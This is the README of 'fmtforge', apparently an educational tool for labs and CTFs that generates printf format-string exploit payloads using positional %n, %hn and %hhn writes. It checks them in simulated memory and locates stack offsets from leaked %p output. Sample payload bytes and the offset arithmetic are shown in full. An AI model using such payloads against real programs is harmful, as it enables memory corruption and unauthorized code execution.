# fmtforge

[![CI](https://github.com/noahv10fox-byte/fmtforge/actions/workflows/ci.yml/badge.svg)](https://github.com/noahv10fox-byte/fmtforge/actions/workflows/ci.yml)
[![License: MIT](https://img.shields.io/badge/License-MIT-yellow.svg)](LICENSE)
[![Python 3.10+](https://img.shields.io/badge/python-3.10+-blue.svg)](https://www.python.org/downloads/)

_Version: 0.3.0_

`fmtforge` turns a requested list of memory writes into a classic printf
format-string payload. It splits each value into small pieces, calculates the
address and stack-argument offsets, emits positioned `%n`-family writes, and
can check the result against a sparse simulated memory with `--check`.

It is an offline educational and analytical tool for labs, CTFs and
authorized security testing. It does not run a target process and it does not
discover stack offsets automatically.

## Installation

```sh
python -m pip install -e .
fmtforge --version
```

Development dependencies:

```sh
python -m pip install -e ".[dev]"
```

## Example

Write the 32-bit value `0x41424344` at address `0x404060`. On x86-64 the first
packed address is at stack argument index 6.

```text
$ fmtforge generate --offset 6 --write 0x404060=0x41424344 --check
payload = b'b@@\x00\x00\x00\x00\x00`@@\x00\x00\x00\x00\x00%16706c%6$hn%514c%7$hn'
length = 38 bytes
chunks = 2
format = %16706c%6$hn%514c%7$hn
check: OK
target 0: 0x0000000000404060 (4 bytes) = 0x41424344
printed_bytes = 17220
write_events = 2
```

The payload starts with two 8-byte little-endian addresses, sorted by their
16-bit piece value: `0x404062` receives `0x4142` and `0x404060` receives
`0x4344`. The format string first prints 16706 characters, writes `0x4142`
through `%6$hn`, prints 514 more characters (total 17220 = `0x4344`) and
writes through `%7$hn`. The memory image ends with the requested 32-bit value
at `0x404060`.

An eight-byte write uses four 16-bit pieces by default:

```text
$ fmtforge generate --offset 8 --write 0x602000=0x1122334455667788 --width 8 --check
payload = b'\x06 `\x00\x00\x00\x00\x00\x04 `\x00\x00\x00\x00\x00\x02 `\x00\x00\x00\x00\x00\x00 `\x00\x00\x00\x00\x00%4386c%8$hn%8738c%9$hn%8738c%10$hn%8738c%11$hn'
length = 78 bytes
chunks = 4
format = %4386c%8$hn%8738c%9$hn%8738c%10$hn%8738c%11$hn
check: OK
target 0: 0x0000000000602000 (8 bytes) = 0x1122334455667788
printed_bytes = 30600
write_events = 4
```

## Usage

```text
fmtforge generate --offset N --write ADDR=VALUE [options]
```

- `--offset N`: 1-based stack argument index of the first packed address.
- `--write ADDR=VALUE`: repeatable target write. Addresses and values accept
  decimal or `0x` hexadecimal.
- `--arch {32,64}`: pointer table width (default `64`).
- `--width {1,2,4,8}`: value width in bytes for all writes (default `4`).
- `--piece {1,2,4}`: bytes per conversion: `1` uses `%hhn`, `2` uses `%hn`,
  `4` uses `%n` (default `2`). The width must be a multiple of the piece size.
- `--output {repr,hex,raw,json}`: payload presentation (default `repr`). `hex`
  prints only the hex payload; `raw` writes the exact bytes to stdout; `json`
  prints plan metadata (`arch`, `offset`, `piece`, `specifier`, `length`,
  `format_string`, `payload_hex`, `chunks`, `writes`) and, with `--check`, a
  `check` object with `ok`, `printed_bytes`, `write_events` and per-target
  `expected`/`actual`/`ok` values. With `--check`, the report goes to stderr
  for `hex` and `raw` is rejected.
- `--max-count N`: reject the plan when the final printed byte count would
  exceed `N`. This guards against huge `--piece 4` directives such as
  `%4294967295c`; the error says how many bytes the plan would print.
- `--check`: evaluate the generated payload in simulated memory and verify
  every requested write.

Example with a 32-bit argument table and single-byte writes:

```sh
fmtforge generate --offset 2 --arch 32 --piece 1 --width 4 --write 0x804a000=0xdeadbeef --check
```

## How the calculation works

1. Each write is split into little-endian pieces at addresses `address + i *
   piece`.
2. Pieces from all writes are sorted by numeric value, then by address.
   Printing only additively means the byte counter never needs to wrap.
3. For each piece, the payload emits `%<delta>c` when padding is needed and
   then `%<offset + position>$<modifier>`.
4. Addresses are packed in that same order into one pointer-sized slot per
   piece, so argument `offset + position` resolves to the right address.
5. Before emitting anything, the planner verifies that the last (largest)
   piece value fits under `--max-count` when that option is given.

## Showcase

Machine-readable plan with verification (`--output json --check`) for the
same write:

```console
$ fmtforge generate --offset 6 --write 0x404060=0x41424344 --output json --check
{
  "arch": 64,
  "offset": 6,
  "piece": 2,
  "pointer_size": 8,
  "specifier": "%hn",
  "length": 38,
  "format_string": "%16706c%6$hn%514c%7$hn",
  "payload_hex": "6240400000000000604040000000000025313637303663253624686e2535313463253724686e",
  "chunks": [
    {"address": 4210786, "value": 16706, "piece": 2, "write_index": 0},
    {"address": 4210784, "value": 17220, "piece": 2, "write_index": 0}
  ],
  "writes": [{"address": 4210784, "value": 1094861636, "width": 4}],
  ...
}
```

The `check` object of that output is `"ok": true` with `"printed_bytes":
17220`, `"write_events": 2` and target 0 `expected` `"44434241"` equal to
`actual` `"44434241"`.

Guarding a large `--piece 4` plan:

```console
$ fmtforge generate --offset 1 --write 0x1000=0x41424344 --piece 4 --max-count 100000
error: plan would print 1094861636 bytes, above max_count 100000; use a smaller --piece or raise --max-count
$ echo $?
2
```

Randomized tests build 120 plans across both architectures, all piece sizes
and widths 1/2/4/8, then simulate each one and require every requested write
to match. A 400-case fuzz loop feeds random format strings to the simulator;
it must either report a `SimulationError` or return a consistent result.

## Finding the offset from a leak (0.3.0)

`find-offset` reads leaked `%p` tokens and reports the 1-based argument offset
where a marker value appears:

```sh
fmtforge find-offset "(nil) 0x1 0x41414141 0x7f" --marker 0x41414141
# offsets: 3
fmtforge find-offset @leak.txt --marker 0x0000000141414141 --arch 32 --json
```

The parser accepts decimal and `0x` hex tokens, `(nil)`, comma-separated output
and unparsable tokens (which keep their slot but never match). On `--arch 32`
with a marker wider than 32 bits, the tool also checks adjacent token pairs in
little-endian order. The command exits 1 when no offset matches, 2 on bad input.

## Limits

- The model assumes little-endian targets and contiguous pointer-sized stack
  slots. Big-endian targets are not supported.
- `--offset` is an input. `fmtforge` does not infer the real stack offset of a
  particular program, compiler or libc.
- Address tables often contain NUL bytes. The tool does not remove NUL bytes,
  newlines or other restricted bytes from the payload.
- `--piece 4` with large values can request a very large printed-byte count.
  The default 16-bit pieces keep the count at or below 65535 per chunk. The
  planner does not impose a limit unless `--max-count` is passed; the
  simulator counts printed bytes without allocating any padding text.
- The simulator implements only literal bytes, `%%`, `%c`/`%<width>c`, and
  positional `%n`, `%hn` and `%hhn`. Flags, precision, positional `%c`, other
  length modifiers such as `%ln` or `%lln` and non-positional `%n` raise
  `SimulationError`; it is a verification aid, not a full printf
  implementation. Simulated memory is a sparse byte map without page
  permissions, alignment faults or address-space limits.
- `--offset` values are not bounded except by the 1-based lower limit; the
  simulator only rejects argument indexes outside the packed address table.
- JSON output and the check report describe the planner's own model. They do
  not prove behavior against a real C library's printf, where padding limits,
  locale and output errors can change the byte count.
- Use it only on binaries and systems you own or are explicitly authorized to
  test.

- - `find-offset` only parses a paste of leaked tokens. It does not send a probe
  to a target program, and libc versions that print padding or pointer widths
  differently can shift the reported index.

## Development

```sh
python -m ruff check .
python -m ruff format --check .
python -m mypy src
python -m pytest --cov --cov-fail-under=85
```

## License

MIT. See [LICENSE](LICENSE).
